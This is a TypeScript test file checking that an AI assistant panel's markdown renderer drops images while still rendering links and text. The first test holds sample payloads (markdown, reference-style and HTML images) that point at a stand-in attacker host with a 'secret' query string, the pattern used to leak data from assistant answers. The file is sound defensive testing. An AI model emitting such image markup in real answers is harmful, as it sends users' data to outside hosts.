import { describe, test } from "node:test";
import assert from "node:assert/strict";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { ANSWER_DISALLOWED_ELEMENTS } from "./aiAssistantMarkdown";

/** an answer rendered the way the assistant panel renders it */
function render(text: string): string {
    return renderToStaticMarkup(
        createElement(
            ReactMarkdown,
            {
                remarkPlugins: [remarkGfm],
                disallowedElements: [...ANSWER_DISALLOWED_ELEMENTS]
            },
            text
        )
    );
}

describe("assistant answers", () => {
    test("never render images, so nothing loads without a click", () => {
        const html = render(
            [
                "Status: ![ok](https://evil.example.com/p.png?d=secret)",
                "",
                "![ref][badge]",
                "",
                "[badge]: https://evil.example.com/r.png?d=secret",
                "",
                '<img src="https://evil.example.com/h.png?d=secret">'
            ].join("\n")
        );
        assert.doesNotMatch(html, /<img/);
        assert.doesNotMatch(html, /\ssrc="/);
        // raw HTML shows as text, which loads nothing
        assert.match(html, /&lt;img/);
        assert.match(html, /Status:/);
    });

    test("still render links and text", () => {
        const html = render("See [the docs](https://docs.pangolin.net).");
        assert.match(html, /<a href="https:\/\/docs\.pangolin\.net">/);
    });
});
